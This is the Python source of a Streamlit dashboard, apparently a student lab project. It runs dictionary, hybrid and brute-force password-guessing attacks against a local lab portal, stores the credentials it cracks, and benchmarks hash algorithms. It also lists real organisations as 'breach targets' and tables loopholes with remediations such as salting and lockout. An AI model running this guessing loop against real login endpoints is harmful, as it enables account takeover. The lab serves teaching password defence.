from datetime import datetime, timezone
import hashlib
from itertools import product
import math
import secrets
import sqlite3
import time
import pandas as pd
import requests
import streamlit as st

LAB_URL = "http://127.0.0.1:8000"
DB_FILE = "pnld_experiments.db"
LEET_MAP = str.maketrans({"a": "4", "e": "3", "i": "1", "o": "0", "s": "5"})
BASE_WORDLIST = [
    "password", "123456", "sunshine", "admin123", "P@ssw0rd",
    "police", "warrant", "welcome", "letmein", "qwerty", "dragon", "shadow"
]

TARGETS = [
    {
        "id": "PNLD",
        "name": "UK Police National Legal Database (PNLD)",
        "sector": "UK Law Enforcement (43 Police Forces)",
        "vector": "Credential Harvesting, Dictionary, Hybrid & Brute-Force",
        "records": "135,000+ Police Officers & Staff",
        "status": "ACTIVE LAB TARGET (127.0.0.1:8000)",
        "active": True,
    },
    {
        "id": "VIAVI",
        "name": "1. Viavi Solutions",
        "sector": "Telecommunications & Network Testing",
        "vector": "Credential Compromise & Dark Web Data Leak",
        "records": "Enterprise Corporate & R&D Records",
        "status": "INTEL ARCHIVED",
        "active": False,
    },
    {
        "id": "NEWCASTLE",
        "name": "2. Newcastle University",
        "sector": "UK Higher Education Sector",
        "vector": "Account Takeover & Ransomware Exfiltration",
        "records": "Staff & Student Identity Directory",
        "status": "INTEL ARCHIVED",
        "active": False,
    },
    {
        "id": "DCPS",
        "name": "3. District of Columbia Public Schools",
        "sector": "US Public Education Infrastructure",
        "vector": "Unauthorized Credential Access & Data Exposure",
        "records": "District Staff & Administrative Records",
        "status": "INTEL ARCHIVED",
        "active": False,
    },
    {
        "id": "ZENITH",
        "name": "4. Zenith Bank",
        "sector": "Banking & Financial Services",
        "vector": "Authentication Bypass & Credential Stuffing",
        "records": "Financial Operations & Account Metadata",
        "status": "INTEL ARCHIVED",
        "active": False,
    },
    {
        "id": "FRONTIER",
        "name": "5. Frontier Airlines",
        "sector": "Commercial Aviation & Passenger Systems",
        "vector": "Third-Party Identity & Credential Exposure",
        "records": "750,000+ Customer & Staff Profiles",
        "status": "INTEL ARCHIVED",
        "active": False,
    },
    {
        "id": "TAYLORMADE",
        "name": "6. TaylorMade & Sun Day Red Golf",
        "sector": "Global Retail & Sports E-Commerce",
        "vector": "Web Portal Credential & Customer Data Breach",
        "records": "E-Commerce Identity & Order Database",
        "status": "INTEL ARCHIVED",
        "active": False,
    },
    {
        "id": "ALLSTATE",
        "name": "7. Allstate",
        "sector": "Insurance & Financial Enterprise",
        "vector": "Automated Credential Stuffing & API Enumeration",
        "records": "Policyholder & Agent Portal Accounts",
        "status": "INTEL ARCHIVED",
        "active": False,
    },
    {
        "id": "MICROSOFT",
        "name": "8. Microsoft",
        "sector": "Cloud & Enterprise Identity (Midnight Blizzard)",
        "vector": "Password Spraying on Legacy Non-MFA Tenant",
        "records": "Corporate OAuth & Executive Mailboxes",
        "status": "INTEL ARCHIVED",
        "active": False,
    },
    {
        "id": "UK_DFE",
        "name": "9. UK Department for Education (DfE)",
        "sector": "UK Central Government",
        "vector": "Shared Portal Identity & Unauthorized Access",
        "records": "National Education & Learner Records",
        "status": "INTEL ARCHIVED",
        "active": False,
    },
]

st.set_page_config(
    page_title="ExfilSquad // Offensive Security C2",
    layout="wide",
    initial_sidebar_state="expanded",
)

if "selected_target" not in st.session_state:
    st.session_state.selected_target = None

st.markdown("""
<style>
    [data-testid="stAppViewContainer"] {
        background-color: #050507;
        color: #e5e7eb;
    }
    [data-testid="stHeader"] {
        background-color: #050507;
    }
    [data-testid="stSidebar"] {
        background-color: #07070a;
        border-right: 1px solid #ff1e1e;
    }
    .exfil-header {
        background-color: #1a0202;
        background-image:
            repeating-linear-gradient(60deg, rgba(255, 20, 20, 0.28) 0px, rgba(255, 20, 20, 0.28) 3px, transparent 3px, transparent 28px),
            repeating-linear-gradient(-60deg, rgba(255, 20, 20, 0.28) 0px, rgba(255, 20, 20, 0.28) 3px, transparent 3px, transparent 28px),
            radial-gradient(circle at 50% 50%, rgba(185, 28, 28, 0.45) 0%, rgba(5, 5, 7, 0.92) 90%);
        border: 1.5px solid #ff1e1e;
        box-shadow: 0 0 22px rgba(255, 30, 30, 0.35), inset 0 0 30px rgba(0, 0, 0, 0.75);
        border-radius: 10px;
        padding: 22px 30px;
        margin-bottom: 20px;
        display: flex;
        align-items: center;
        justify-content: space-between;
    }
    .header-left-box {
        background: rgba(0, 0, 0, 0.78);
        border: 1px solid rgba(255, 30, 30, 0.55);
        padding: 10px 18px;
        border-radius: 8px;
    }
    .header-right {
        text-align: right;
        background: rgba(0, 0, 0, 0.75);
        padding: 12px 20px;
        border-radius: 8px;
        border-right: 4px solid #ff1e1e;
    }
    .header-right h2 {
        margin: 0;
        color: #ffffff;
        font-size: 21px;
        letter-spacing: 1px;
        text-transform: uppercase;
    }
    .header-right p {
        margin: 5px 0 0 0;
        color: #f3f4f6;
        font-size: 12.5px;
        font-family: Consolas, monospace;
    }
    .red-badge {
        display: inline-block;
        background: rgba(220, 38, 38, 0.35);
        border: 1px solid #ff1e1e;
        color: #fecaca;
        padding: 3px 10px;
        border-radius: 4px;
        font-size: 11px;
        font-family: Consolas, monospace;
        font-weight: 700;
        margin-bottom: 6px;
    }
    .sidebar-logo-box {
        background: #000000;
        border: 1px solid #ff1e1e;
        box-shadow: 0 0 12px rgba(255, 30, 30, 0.3);
        border-radius: 6px;
        padding: 10px 6px;
        text-align: center;
        margin-bottom: 12px;
    }
    .kpi-card {
        background: #0b0b10;
        border: 1px solid #27272a;
        border-left: 4px solid #ff1e1e;
        box-shadow: 0 0 12px rgba(255, 30, 30, 0.1);
        padding: 16px 18px;
        border-radius: 6px;
    }
    .kpi-title {
        font-size: 11px;
        text-transform: uppercase;
        color: #9ca3af;
        letter-spacing: 0.8px;
        font-family: Consolas, monospace;
    }
    .kpi-val {
        font-size: 27px;
        font-weight: 800;
        margin-top: 6px;
        color: #ffffff;
        font-family: Consolas, monospace;
    }
    .kpi-sub {
        font-size: 11.5px;
        color: #ff4d4d;
        margin-top: 4px;
    }
    .target-card {
        background: #0b0b10;
        border: 1px solid #27272a;
        border-top: 3px solid #52525b;
        border-radius: 8px;
        padding: 16px 18px;
        margin-bottom: 10px;
        min-height: 155px;
    }
    .target-card-active {
        background: linear-gradient(145deg, #160404 0%, #0b0b10 100%);
        border: 1.5px solid #ff1e1e;
        border-top: 4px solid #ff1e1e;
        box-shadow: 0 0 18px rgba(255, 30, 30, 0.25);
        border-radius: 8px;
        padding: 16px 18px;
        margin-bottom: 10px;
        min-height: 155px;
    }
    .t-title { font-size: 16px; font-weight: 800; color: #ffffff; margin-bottom: 4px; }
    .t-sector { font-size: 12px; color: #f87171; font-family: Consolas, monospace; margin-bottom: 8px; }
    .t-meta { font-size: 12px; color: #9ca3af; line-height: 1.45; }
    .stButton>button {
        background-color: #b91c1c !important;
        color: white !important;
        border: 1px solid #ff1e1e !important;
        font-weight: 700 !important;
        font-family: Consolas, monospace !important;
    }
    .stButton>button:hover {
        background-color: #dc2626 !important;
        box-shadow: 0 0 12px rgba(255, 30, 30, 0.6) !important;
    }
</style>
""", unsafe_allow_html=True)

SIDEBAR_LOGO_SVG = (
    '<div class="sidebar-logo-box">'
    '<svg width="100%" height="52" viewBox="0 0 360 60" xmlns="http://www.w3.org/2000/svg">'
    '<text x="50%" y="44" text-anchor="middle" font-family="Consolas, monospace" '
    'font-size="42" font-weight="900" fill="none" stroke="#ff1e1e" stroke-width="2.2" '
    'stroke-dasharray="6,2" style="filter: drop-shadow(0 0 6px #ff1e1e);">ExfilSquad</text>'
    '</svg></div>'
)

BANNER_HTML = (
    '<div class="exfil-header">'
    '<div class="header-left-box">'
    '<svg width="320" height="58" viewBox="0 0 370 62" xmlns="http://www.w3.org/2000/svg">'
    '<text x="50%" y="46" text-anchor="middle" font-family="Consolas, monospace" '
    'font-size="44" font-weight="900" fill="none" stroke="#ff1e1e" stroke-width="2.4" '
    'stroke-dasharray="7,2.2" style="filter: drop-shadow(0 0 8px #ff1e1e);">ExfilSquad</text>'
    '</svg></div>'
    '<div class="header-right">'
    '<span class="red-badge">EXFILSQUAD // RED-TEAM C2 CONSOLE</span>'
    '<h2>Offensive Credential & Cryptographic Audit Platform</h2>'
    '<p>Global Breach Intelligence & Localhost Simulation Engine | Engagement: EXFIL-PNLD-2026-04</p>'
    '</div></div>'
)


def init_db():
    conn = sqlite3.connect(DB_FILE)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS experiments (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            created_at TEXT,
            mode TEXT,
            server_posture TEXT,
            attempts INTEGER,
            successes INTEGER,
            locked_accounts INTEGER,
            elapsed_seconds REAL,
            cracked_users TEXT,
            status TEXT
        )
    """)
    conn.execute("""
        CREATE TABLE IF NOT EXISTS cracked_passwords (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            created_at TEXT,
            mode TEXT,
            username TEXT,
            password TEXT,
            attempts_used INTEGER
        )
    """)
    conn.commit()
    return conn


def get_candidates(mode: str) -> list[str]:
    if mode == "dictionary":
        return list(BASE_WORDLIST)
    if mode == "hybrid":
        out = list(BASE_WORDLIST)
        for root in ("police", "warrant", "password", "admin"):
            for v in (f"{root}2024", f"{root}2025", root.translate(LEET_MAP)):
                if v not in out:
                    out.append(v)
        return out
    return [
        "".join(chars)
        for k in range(1, 4)
        for chars in product("abc123", repeat=k)
    ]


def run_direct_attack(mode: str, max_attempts: int):
    started = time.monotonic()
    h = requests.get(f"{LAB_URL}/health", timeout=2).json()
    posture = h.get("posture", h.get("security_mode", "vulnerable"))

    r_acc = requests.get(f"{LAB_URL}/lab/accounts", timeout=2)
    if r_acc.status_code != 200:
        r_acc = requests.get(f"{LAB_URL}/api/officers", timeout=2)
    accounts = r_acc.json()["accounts"]

    candidates = get_candidates(mode)
    attempts = 0
    locked_count = 0
    cracked_list = []

    for username in accounts:
        user_tries = 0
        for pw in candidates:
            if attempts >= max_attempts:
                break
            res = requests.post(
                f"{LAB_URL}/login", json={"username": username, "password": pw}, timeout=2)
            if res.status_code == 404:
                res = requests.post(
                    f"{LAB_URL}/api/login", json={"username": username, "password": pw}, timeout=2)
            body = res.json()
            attempts += 1
            user_tries += 1

            if body.get("locked") is True:
                locked_count += 1
                break
            if body.get("authenticated") is True:
                cracked_list.append(
                    {"username": username, "password": pw, "tries": user_tries})
                break
        if attempts >= max_attempts:
            break

    elapsed = round(time.monotonic() - started, 4)
    now = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S")
    cracked_str = ", ".join(
        f"{c['username']}={c['password']}" for c in cracked_list) or "None"

    conn = init_db()
    conn.execute(
        """INSERT INTO experiments(
            created_at, mode, server_posture, attempts, successes,
            locked_accounts, elapsed_seconds, cracked_users, status
        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)""",
        (now, mode, posture, attempts, len(cracked_list),
         locked_count, elapsed, cracked_str, "completed"),
    )
    for c in cracked_list:
        conn.execute(
            """INSERT INTO cracked_passwords(
                created_at, mode, username, password, attempts_used
            ) VALUES (?, ?, ?, ?, ?)""",
            (now, mode, c["username"], c["password"], c["tries"]),
        )
    conn.commit()
    conn.close()


# Top ExfilSquad Header
st.markdown(BANNER_HTML, unsafe_allow_html=True)

# Sidebar Navigation & Controls
with st.sidebar:
    st.markdown(SIDEBAR_LOGO_SVG, unsafe_allow_html=True)

    if st.session_state.selected_target is not None:
        if st.button("⬅ Back to All Affected Companies", use_container_width=True):
            st.session_state.selected_target = None
            st.rerun()
        st.markdown("---")

    try:
        h = requests.get(f"{LAB_URL}/health", timeout=1.5).json()
        posture = h.get("posture", h.get(
            "security_mode", "vulnerable")).upper()
        st.success(f"PNLD LAB ONLINE: 127.0.0.1:8000 ({posture})")
    except Exception:
        st.error("PNLD LAB OFFLINE: Start victim_pnld_portal.py")

    if st.session_state.selected_target == "PNLD":
        st.markdown("#### 🔥 Launch ExfilSquad Attack")
        sel_mode = st.selectbox(
            "Attack Vector", ["dictionary", "hybrid", "brute_force"])
        sel_limit = st.slider("Max Attempts Ceiling",
                              min_value=20, max_value=200, value=160, step=10)

        if st.button("EXECUTE EXFILSQUAD AGENT", use_container_width=True):
            try:
                with st.spinner(f"Executing {sel_mode.upper()} attack against PNLD..."):
                    run_direct_attack(sel_mode, sel_limit)
                st.success(f"{sel_mode.upper()} run logged!")
                time.sleep(0.3)
                st.rerun()
            except Exception as e:
                st.error(f"Attack failed: {e}")

        if st.button("Run All 3 Vectors (Auto-Suite)", use_container_width=True):
            try:
                with st.spinner("Running Dictionary, Hybrid & Brute-Force suite..."):
                    run_direct_attack("dictionary", 150)
                    run_direct_attack("hybrid", 180)
                    run_direct_attack("brute_force", 150)
                st.rerun()
            except Exception as e:
                st.error(f"Error: {e}")

    st.markdown("---")
    st.markdown("#### 👥 ExfilSquad Operators")
    st.markdown(
        "- **Hammad Malik** (`20073974`)\n"
        "- **Ahsan Shabbir** (`20102960`)\n"
        "- **Malik Saif Ullah** (`20100856`)\n"
        "- **Module:** B9AI106 — DBS"
    )


# ==============================================================================
# VIEW 1: AFFECTED COMPANIES DIRECTORY (LANDING SCREEN)
# ==============================================================================
if st.session_state.selected_target != "PNLD":
    st.subheader(
        "🌐 ExfilSquad Threat Intelligence — Contemporaneous Breach Targets Directory")
    st.caption(
        "Major organisations targeted during the same cyber-breach wave as the UK Police National Legal Database (PNLD). "
        "Select **UK Police National Legal Database (PNLD)** below to enter the active C2 Attack & Cryptographic Audit Console."
    )

    cols = st.columns(2)
    for idx, t in enumerate(TARGETS):
        with cols[idx % 2]:
            card_cls = "target-card-active" if t["active"] else "target-card"
            badge_col = "#ff1e1e" if t["active"] else "#71717a"
            st.markdown(
                f'<div class="{card_cls}">'
                f'<span class="red-badge" style="border-color:{badge_col};">{t["status"]}</span>'
                f'<div class="t-title">{t["name"]}</div>'
                f'<div class="t-sector">SECTOR: {t["sector"]}</div>'
                f'<div class="t-meta"><b>Attack Vector:</b> {t["vector"]}<br>'
                f'<b>Exposed Scope:</b> {t["records"]}</div></div>',
                unsafe_allow_html=True,
            )
            if t["active"]:
                if st.button("🎯 OPEN PNLD C2 ATTACK CONSOLE", key=f"btn_{t['id']}", use_container_width=True):
                    st.session_state.selected_target = "PNLD"
                    st.rerun()
            else:
                if st.button(f"View {t['name']} Dossier", key=f"btn_{t['id']}", use_container_width=True):
                    st.info(
                        f"**{t['name']}** ({t['sector']}) is catalogued as a contemporaneous breach case study. "
                        f"Click **🎯 OPEN PNLD C2 ATTACK CONSOLE** on the first card to launch live localhost simulations."
                    )
    st.stop()


# ==============================================================================
# VIEW 2: PNLD C2 ATTACK & CRYPTOGRAPHIC AUDIT CONSOLE
# ==============================================================================
conn = init_db()
df = pd.read_sql_query("SELECT * FROM experiments ORDER BY id DESC", conn)
creds = pd.read_sql_query(
    "SELECT * FROM cracked_passwords ORDER BY id DESC", conn)
conn.close()

total_runs = len(df)
total_attempts = int(df["attempts"].sum()) if not df.empty else 0
total_cracked = int(creds["username"].nunique()) if not creds.empty else 0
total_locked = int(df["locked_accounts"].sum()) if not df.empty else 0

k1, k2, k3, k4 = st.columns(4)
with k1:
    st.markdown(
        f'<div class="kpi-card"><div class="kpi-title">ExfilSquad Operations</div>'
        f'<div class="kpi-val">{total_runs} Runs</div>'
        f'<div class="kpi-sub">Bounded LangGraph Simulations</div></div>',
        unsafe_allow_html=True,
    )
with k2:
    st.markdown(
        f'<div class="kpi-card"><div class="kpi-title">Total Auth Payloads Sent</div>'
        f'<div class="kpi-val">{total_attempts}</div>'
        f'<div class="kpi-sub">Safety Ceiling: 200 / run</div></div>',
        unsafe_allow_html=True,
    )
with k3:
    st.markdown(
        f'<div class="kpi-card"><div class="kpi-title">Compromised PNLD Officers</div>'
        f'<div class="kpi-val" style="color:#ff1e1e;">{total_cracked} / 8</div>'
        f'<div class="kpi-sub">{round(total_cracked/8*100, 1)}% Force Accounts Breached</div></div>',
        unsafe_allow_html=True,
    )
with k4:
    st.markdown(
        f'<div class="kpi-card"><div class="kpi-title">Lockout / Defence Triggers</div>'
        f'<div class="kpi-val" style="color:#22c55e;">{total_locked}</div>'
        f'<div class="kpi-sub">Blocked in Patched Posture</div></div>',
        unsafe_allow_html=True,
    )

st.write("")

tab1, tab2, tab3, tab4 = st.tabs([
    "🎯 1. C2 Attack Telemetry & Graphs",
    "🔓 2. Exfiltrated Credential Vault",
    "⚡ 3. Cryptographic Hash Benchmark",
    "🛡️ 4. Loophole & Entropy Auditor",
])

with tab1:
    if df.empty:
        st.warning(
            "Click **'Run All 3 Vectors (Auto-Suite)'** in the left sidebar to populate telemetry.")
    else:
        c_left, c_right = st.columns(2)
        with c_left:
            st.subheader("Attack Vector Efficacy (Attempts vs Cracked)")
            summary = df.groupby("mode", as_index=False)[
                ["attempts", "successes"]].max()
            st.bar_chart(summary.set_index("mode"),
                         color=["#ff1e1e", "#f59e0b"])
        with c_right:
            st.subheader("Vulnerable vs Patched Posture Impact")
            post_summary = df.groupby("server_posture", as_index=False)[
                ["successes", "locked_accounts"]].max()
            st.bar_chart(post_summary.set_index("server_posture"),
                         color=["#ff1e1e", "#22c55e"])

        st.subheader("ExfilSquad Experiment Telemetry Log")
        st.dataframe(df, use_container_width=True)

with tab2:
    st.subheader("Exfiltrated PNLD Officer Credentials Vault")
    if creds.empty:
        st.info(
            "Click 'Run All 3 Vectors (Auto-Suite)' in sidebar to populate cracked credentials.")
    else:
        st.dataframe(creds, use_container_width=True)

    st.subheader("Forensic Breakdown by Password Construction Category (A–F)")
    cat_data = pd.DataFrame([
        {"Officer": "pc_smith",     "Category": "Cat-A: 3-char PIN",
            "Attack Vector": "Brute-Force (abc123)", "Status": "COMPROMISED (b2a — 103 tries)"},
        {"Officer": "pc_jones",     "Category": "Cat-A: Dictionary Word",
            "Attack Vector": "Dictionary",           "Status": "COMPROMISED (sunshine — 3 tries)"},
        {"Officer": "it_support",   "Category": "Cat-A: Default Admin",
            "Attack Vector": "Dictionary",           "Status": "COMPROMISED (admin123 — 4 tries)"},
        {"Officer": "sgt_taylor",   "Category": "Cat-B: Famous Complex",
            "Attack Vector": "Dictionary / Hybrid",  "Status": "COMPROMISED (P@ssw0rd — 5 tries)"},
        {"Officer": "insp_wilson",  "Category": "Cat-C: Word + Year",
            "Attack Vector": "Hybrid Rule Mutation", "Status": "COMPROMISED (police2024 — 13 tries)"},
        {"Officer": "det_brown",    "Category": "Cat-D: Leetspeak",
            "Attack Vector": "Hybrid Rule Mutation", "Status": "COMPROMISED (p0l1c3 — 15 tries)"},
        {"Officer": "supt_clark",   "Category": "Cat-E: 16-char Random",
            "Attack Vector": "All Vectors Tested",   "Status": "SURVIVED (SAFE)"},
        {"Officer": "chief_davies", "Category": "Cat-F: 4-Word Passphrase",
            "Attack Vector": "All Vectors Tested",   "Status": "SURVIVED (SAFE)"},
    ])
    st.dataframe(cat_data, use_container_width=True)

with tab3:
    st.subheader("Cryptographic Hash Speed & Attack Cost Benchmark")
    pw_bytes = b"police2024"
    salt = secrets.token_bytes(16)
    bench_specs = [
        ("Raw-MD5",       "Unsalted",        "1 pass",
         25000, lambda: hashlib.md5(pw_bytes).digest()),
        ("Raw-SHA1",      "Unsalted",        "1 pass",
         25000, lambda: hashlib.sha1(pw_bytes).digest()),
        ("Raw-SHA256",    "Unsalted",        "1 pass",
         25000, lambda: hashlib.sha256(pw_bytes).digest()),
        ("PBKDF2-SHA256", "16B Random Salt", "120,000 rounds",    40,
         lambda: hashlib.pbkdf2_hmac("sha256", pw_bytes, salt, 120_000)),
        ("Scrypt-KDF",    "16B Random Salt", "N=16384, r=8",      20,
         lambda: hashlib.scrypt(pw_bytes, salt=salt, n=16384, r=8, p=1)),
    ]
    b_rows = []
    md5_speed = None
    for name, salt_mode, rounds, count, fn in bench_specs:
        fn()
        t0 = time.perf_counter()
        for _ in range(count):
            fn()
        dt = time.perf_counter() - t0
        speed = count / dt
        ms = (dt / count) * 1000.0
        if md5_speed is None:
            md5_speed = speed
        b_rows.append({
            "Algorithm": name,
            "Salt": salt_mode,
            "Work Factor": rounds,
            "Hashes / sec": round(speed, 1),
            "Time per Hash (ms)": round(ms, 4),
            "Slowdown Factor vs MD5": round(md5_speed / speed, 1),
        })
    bdf = pd.DataFrame(b_rows)
    st.dataframe(bdf, use_container_width=True)
    st.bar_chart(bdf.set_index("Algorithm")[
                 "Slowdown Factor vs MD5"], color="#ff1e1e")

with tab4:
    st.subheader("Identified PNLD Loopholes & Live Password Entropy Tester")
    st.markdown("""
    | ID | Vulnerability / Loophole Identified in Code | Impact | Remediation Applied in Patched Mode |
    |---|---|---|---|
    | **LH-01** | Public Username Exposure on `/staff-directory` & `/lab/accounts` | Gives attacker valid officer usernames for targeted guessing | Restrict directory behind authentication |
    | **LH-02** | Unsalted `hashlib.md5()` in `hash_password()` + weak PINs/words | Allows rapid dictionary, hybrid & brute-force recovery | Per-user 16B salt + `PBKDF2-HMAC-SHA256` (120k rounds) + 14-char/passphrase policy |
    | **LH-03** | No failed-attempt counter or lockout on `POST /login` | Unlimited rapid automated attempts | Automatic account lockout after **5 failed attempts** |
    """)

    st.markdown(
        "#### 🔍 Live Password Entropy & Policy Evaluator (NIST SP 800-63B / NCSC)")
    test_pw = st.text_input(
        "Enter a candidate password to audit:", value="police2024")
    pool = (
        (26 if any(c.islower() for c in test_pw) else 0)
        + (26 if any(c.isupper() for c in test_pw) else 0)
        + (10 if any(c.isdigit() for c in test_pw) else 0)
        + (33 if any(not c.isalnum() for c in test_pw) else 0)
    )
    entropy = round(len(test_pw) * math.log2(max(pool, 2)), 1)
    c1, c2, c3 = st.columns(3)
    c1.metric("Length", f"{len(test_pw)} chars")
    c2.metric("Estimated Entropy", f"{entropy} bits")
    c3.metric("ExfilSquad Policy Verdict", "ACCEPT (Strong)" if len(
        test_pw) >= 14 and entropy >= 65 else "REJECT (Vulnerable)")
